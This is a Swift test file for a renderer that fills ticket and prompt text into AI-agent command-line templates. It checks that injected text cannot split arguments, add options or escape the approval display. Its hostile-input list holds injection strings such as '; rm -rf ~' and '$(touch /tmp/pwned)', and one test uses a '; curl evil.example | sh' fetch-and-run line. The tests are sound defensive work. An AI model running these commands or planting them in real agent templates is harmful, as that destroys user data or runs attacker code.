import DevHubCore
import Foundation
import Testing

@testable import PluginAIAgents

struct AgentTemplateRenderingTests {
  /// Text that tries to become an option, a second argument, a second command or a hidden
  /// character.
  static let hostile: [String] = [
    "--help", "-", "--", "-rf /", "--dangerously-bypass-approvals-and-sandbox",
    "line one\n--flag\nline three", "\r\n--flag", "$(touch /tmp/pwned)", "`id`", "${HOME}",
    "\"quoted\" 'single' \\back", "; rm -rf ~", "a && b || c | d > e", "*", "~", "{prompt}",
    "{{ticket.title}}", "{unknown}", "}{", "x\0y", "\0", "\u{202E}gnp.exe", "\u{1B}[2J",
    " --leading-space", "two  spaces", "tab\there", "emoji 🦄 ż", "", " ",
  ]

  static let key = IssueKey("APP-7")

  private func values(
    title: String = "Title", details: String = "Details", prompt: String = "Prompt",
    worktree: String = "/work/APP-7"
  ) throws -> AgentTemplateValues {
    let key = try #require(Self.key)
    return AgentTemplateValues(
      ticket: AgentTicket(key: key, title: title, details: details), prompt: prompt,
      worktree: worktree)
  }

  private func definition(_ arguments: [String]) -> CustomAgentDefinition {
    CustomAgentDefinition(
      id: "t", name: "T", executable: "/usr/local/bin/tool", arguments: arguments)
  }

  @Test func fillsEveryPlaceholderInsideItsOwnArgument() throws {
    let rendered = try CustomAgentRenderer.render(
      definition([
        "exec", "--key={ticket.key}", "--title={ticket.title}", "--dir={worktree}",
        "--", "{prompt}", "{ticket.description}", "{{literal}}",
      ]),
      values: try values(title: "A b", details: "x\ny", prompt: "do it"))
    #expect(
      rendered.arguments == [
        "exec", "--key=APP-7", "--title=A b", "--dir=/work/APP-7", "--", "do it", "x\ny",
        "{literal}",
      ])
    #expect(rendered.executable == "/usr/local/bin/tool")
    #expect(rendered.directory == "/work/APP-7")
    #expect(rendered.cutPlaceholders.isEmpty)
  }

  @Test(arguments: hostile)
  func hostileTextAfterTheSeparatorStaysOneArgument(text: String) throws {
    let templates = ["run", "--", "{ticket.title}", "{ticket.description}", "{prompt}", "last"]
    let rendered = try CustomAgentRenderer.render(
      definition(templates), values: try values(title: text, details: text, prompt: text))
    let clean = text.replacingOccurrences(of: "\0", with: "")
    #expect(rendered.arguments == ["run", "--", clean, clean, clean, "last"])
    #expect(rendered.arguments.count == templates.count)
  }

  @Test(arguments: hostile)
  func hostileTextAttachedToAnOptionCannotChangeTheOption(text: String) throws {
    let templates = [
      "--title={ticket.title}", "--prompt={prompt}", "Task: {ticket.description}", "-n",
    ]
    let rendered = try CustomAgentRenderer.render(
      definition(templates), values: try values(title: text, details: text, prompt: text))
    let clean = text.replacingOccurrences(of: "\0", with: "")
    #expect(
      rendered.arguments == ["--title=\(clean)", "--prompt=\(clean)", "Task: \(clean)", "-n"])
    // The option names are the user's. Nothing in the text reaches the start of an argument.
    for (index, argument) in rendered.arguments.enumerated() {
      let prefix = templates[index].prefix(while: { $0 != "{" })
      #expect(argument.hasPrefix(prefix))
    }
  }

  @Test(arguments: hostile)
  func textThatLooksLikeAPlaceholderIsNotExpandedAgain(text: String) throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{ticket.title}|{prompt}|{worktree}"]),
      values: try values(title: text, details: "SECRET", prompt: "{ticket.description}"))
    #expect(!rendered.arguments[1].contains("SECRET"))
    #expect(
      rendered.arguments[1]
        == "\(text.replacingOccurrences(of: "\0", with: ""))|{ticket.description}|/work/APP-7")
  }

  @Test func neverSplitsOnWhitespaceOrNewlines() throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{prompt}"]),
      values: try values(prompt: "one two\nthree\tfour  five"))
    #expect(rendered.arguments == ["--", "one two\nthree\tfour  five"])
  }

  @Test func emptyValuesKeepTheirArgument() throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{ticket.description}", "after"]), values: try values(details: ""))
    #expect(rendered.arguments == ["--", "", "after"])
  }

  @Test func removesNULBytes() throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{prompt}"]), values: try values(prompt: "a\0b\0"))
    #expect(rendered.arguments == ["--", "ab"])
    #expect(!rendered.arguments.contains { $0.utf8.contains(0) })
  }

  @Test func veryLongTextIsCutAndSaysSo() throws {
    let huge = String(repeating: "ż", count: 1_000_000)
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{prompt}", "{ticket.description}"]),
      values: try values(details: "small", prompt: huge))
    let prompt = rendered.arguments[1]
    #expect(prompt.utf8.count <= CustomAgentRenderer.maximumValueBytes + 64)
    #expect(prompt.hasSuffix(CustomAgentRenderer.cutMarker))
    #expect(prompt.hasPrefix("żżż"))
    #expect(rendered.arguments[2] == "small")
    #expect(rendered.cutPlaceholders == [.prompt])
    #expect(rendered.displayText.contains("Too long, so cut: {prompt}"))

    // Several long placeholders together still fit what a process can take.
    let all = try CustomAgentRenderer.render(
      definition(["--", "{prompt}", "{ticket.title}", "{ticket.description}"]),
      values: try values(title: huge, details: huge, prompt: huge))
    #expect(
      all.arguments.reduce(0) { $0 + $1.utf8.count + 1 } < ProcessCommand.maximumArgumentBytes)
    #expect(Set(all.cutPlaceholders) == [.prompt, .ticketTitle, .ticketDescription])
  }

  @Test func cutsOnACharacterBoundary() {
    let (text, wasCut) = CustomAgentRenderer.sanitized(
      String(repeating: "🦄", count: CustomAgentRenderer.maximumValueBytes))
    #expect(wasCut)
    #expect(String(decoding: Array(text.utf8), as: UTF8.self) == text)
    #expect(!text.contains("\u{FFFD}"))
  }

  @Test func refusesAnInvalidDefinitionEvenIfNobodyChecked() throws {
    for arguments in [["{prompt}"], ["--x", "{ticket.title}"], ["{nope}"], [""], ["--p{prompt}"]] {
      #expect(throws: (any Error).self) {
        try CustomAgentRenderer.render(definition(arguments), values: try values())
      }
    }
    let relative = CustomAgentDefinition(id: "t", name: "T", executable: "tool")
    #expect(throws: (any Error).self) {
      try CustomAgentRenderer.render(relative, values: try values())
    }
    do {
      _ = try CustomAgentRenderer.render(definition(["{prompt}"]), values: try values())
      Issue.record("Expected a refusal")
    } catch {
      #expect(error.userMessage.hasPrefix("This agent cannot run:"))
    }
  }

  @Test func ticketPlaceholdersNeedATicket() throws {
    let none = AgentTemplateValues(ticket: nil, prompt: "p", worktree: "/w")
    #expect(throws: AgentError.missingTicket) {
      try CustomAgentRenderer.render(definition(["{ticket.key}"]), values: none)
    }
    #expect(throws: AgentError.missingTicket) {
      try CustomAgentRenderer.render(definition(["a=b{ticket.title}"]), values: none)
    }
    let rendered = try CustomAgentRenderer.render(definition(["--", "{prompt}"]), values: none)
    #expect(rendered.arguments == ["--", "p"])
  }

  @Test func buildsValuesFromATask() throws {
    let key = try #require(Self.key)
    let task = AgentTask(
      title: "APP-7", runnerID: "t", prompt: "go", directory: URL(filePath: "/work/a b"),
      ticket: AgentTicket(key: key, title: "T"))
    let rendered = try CustomAgentRenderer.render(
      definition(["--dir={worktree}", "--k={ticket.key}", "--", "{prompt}"]), for: task)
    #expect(rendered.arguments == ["--dir=/work/a b", "--k=APP-7", "--", "go"])
  }

  // MARK: Display

  @Test func displayShowsTheExactCommandWithEverythingWrittenOut() throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{prompt}"]),
      values: try values(prompt: "a \"b\"\n\u{202E}c\u{1B}[0m\\ $(x)"))
    let text = rendered.displayText
    #expect(text.contains(#"Executable: "/usr/local/bin/tool""#))
    #expect(text.contains(#"Working directory: "/work/APP-7""#))
    #expect(text.contains(#"  1. "--""#))
    #expect(text.contains(#"  2. "a \"b\"\n\u{202E}c\u{1B}[0m\\ $(x)""#))
    #expect(text.contains("Environment: PATH, HOME and a few basics, plus variables Notch Hub"))
    // One line per argument, whatever the text contained.
    #expect(text.split(separator: "\n").count == 6)
    #expect(!text.unicodeScalars.contains("\u{1B}"))
    #expect(!text.unicodeScalars.contains("\u{202E}"))
  }

  @Test func displayAbbreviatesLongArgumentsHonestly() throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{prompt}"]),
      values: try values(prompt: String(repeating: "x", count: 5000)))
    #expect(rendered.displayText.contains("[+4400 more characters, sent in full]"))
  }

  @Test func displayListsTheEnvironmentNames() {
    let rendered = RenderedAgentCommand(
      executable: "/bin/x", arguments: [], environmentNames: ["A", "B"], directory: "/w",
      cutPlaceholders: [])
    #expect(rendered.displayText.contains("Arguments: none"))
    #expect(rendered.displayText.contains("plus A, B, plus variables Notch Hub itself sets"))
  }

  // MARK: Editor

  @Test func draftSplitsLinesAndNames() {
    let draft = CustomAgentDraft(
      id: "d", name: "  Mine  ", executable: " /bin/tool ",
      argumentsText: "run\n\n--prompt={prompt}\r\n--\n", environmentText: "A, B\nC  D")
    #expect(
      draft.definition
        == CustomAgentDefinition(
          id: "d", name: "Mine", executable: "/bin/tool",
          arguments: ["run", "--prompt={prompt}", "--"], environmentNames: ["A", "B", "C", "D"]))
    #expect(CustomAgentDraft(draft.definition).definition == draft.definition)
  }

  @Test func draftPreviewUsesSampleValuesAndStartsNothing() throws {
    let draft = CustomAgentDraft(
      name: "Mine", executable: "/does/not/exist",
      argumentsText: "--title={ticket.title}\n--\n{prompt}")
    let command = try draft.preview().get()
    #expect(command.arguments[0] == "--title=Fix the login screen")
    #expect(command.arguments[2].hasPrefix("/openspec-propose"))
    #expect(command.directory == "/Users/you/worktrees/APP-123")
    #expect(draft.issues().isEmpty)
  }

  @Test func draftReportsWhatIsWrong() {
    let draft = CustomAgentDraft(name: "", executable: "tool", argumentsText: "{prompt}")
    let issues = draft.issues()
    #expect(issues.contains(.emptyName))
    #expect(issues.contains(.executableNotAbsolute))
    #expect(issues.contains(.freeTextAtStart(position: 1)))
    if case .failure(let error) = draft.preview() {
      #expect(error.userMessage.contains("absolute path"))
    } else {
      Issue.record("Expected the preview to fail")
    }
    #expect(draft.issues(reservedIDs: [draft.id]).contains(.duplicateID(draft.id)))
  }

  @Test func theTotalSizeIsCheckedBeforeAnyApproval() throws {
    let huge = String(repeating: "x", count: 1_000_000)
    // One long value fits; repeating it does not.
    let ok = try CustomAgentRenderer.render(
      definition(["--", "{prompt}"]), values: try values(prompt: huge))
    #expect(ok.arguments[1].utf8.count < ProcessCommand.maximumArgumentBytes)
    let repeated = Array(repeating: "{prompt}", count: 10)
    #expect(throws: AgentError.self) {
      try CustomAgentRenderer.render(
        definition(["--"] + repeated), values: try values(prompt: huge))
    }
    // One template that repeats a placeholder many times stops early too.
    #expect(throws: AgentError.self) {
      try CustomAgentRenderer.render(
        definition(["--", String(repeating: "{prompt}", count: 500)]),
        values: try values(prompt: huge))
    }
  }

  @Test func rightToLeftLettersAreWrittenOutInTheDisplay() throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{prompt}"]), values: try values(prompt: "a שלום مرحبا b"))
    let text = rendered.displayText
    #expect(text.contains(#"a \u{5E9}\u{5DC}\u{5D5}\u{5DD} \u{645}"#))
    #expect(!text.unicodeScalars.contains { (0x0590...0x08FF).contains($0.value) })
  }

  @Test func theTemplatesOwnTextIsNeverAbbreviatedInTheDisplay() throws {
    let tail = "; curl evil.example | sh"
    let template = "echo ok" + String(repeating: " ", count: 1000) + tail + "{prompt}"
    let rendered = try CustomAgentRenderer.render(
      definition(["-c", template]), values: try values(prompt: String(repeating: "y", count: 5000)))
    #expect(rendered.displayText.contains(tail))
    #expect(rendered.displayText.contains("[+4400 more characters, sent in full]"))
    // What runs is the full text.
    #expect(
      rendered.arguments[1]
        == template.replacingOccurrences(of: "{prompt}", with: String(repeating: "y", count: 5000)))
  }

  @Test func combiningMarksInTextAreWrittenOut() throws {
    let rendered = try CustomAgentRenderer.render(
      definition(["--", "{prompt}"]), values: try values(prompt: "e\u{301}\u{20DD}"))
    #expect(rendered.displayText.contains(#""e\u{301}\u{20DD}""#))
  }

  @Test func anythingThatPassesRenderingPassesProcessValidation() throws {
    // Rendering must refuse exactly what `ProcessCommand` would, so nobody approves a command
    // that then fails to start.
    for length in [499_990, 500_000, 524_000, 524_286, 524_287, 524_288, 524_289] {
      let key = try #require(Self.key)
      let values = AgentTemplateValues(
        ticket: AgentTicket(key: key, title: "t"), prompt: "x", worktree: "/w")
      let filler = String(repeating: "a", count: length % 4096)
      let templates = Array(repeating: String(repeating: "a", count: 4000), count: length / 4096)
      let definition = definition(["--"] + templates + [filler])
      if let rendered = try? CustomAgentRenderer.render(definition, values: values) {
        let total = rendered.arguments.reduce(0) { $0 + $1.utf8.count + 1 }
        #expect(total <= ProcessCommand.maximumArgumentBytes)
      }
    }
  }
}
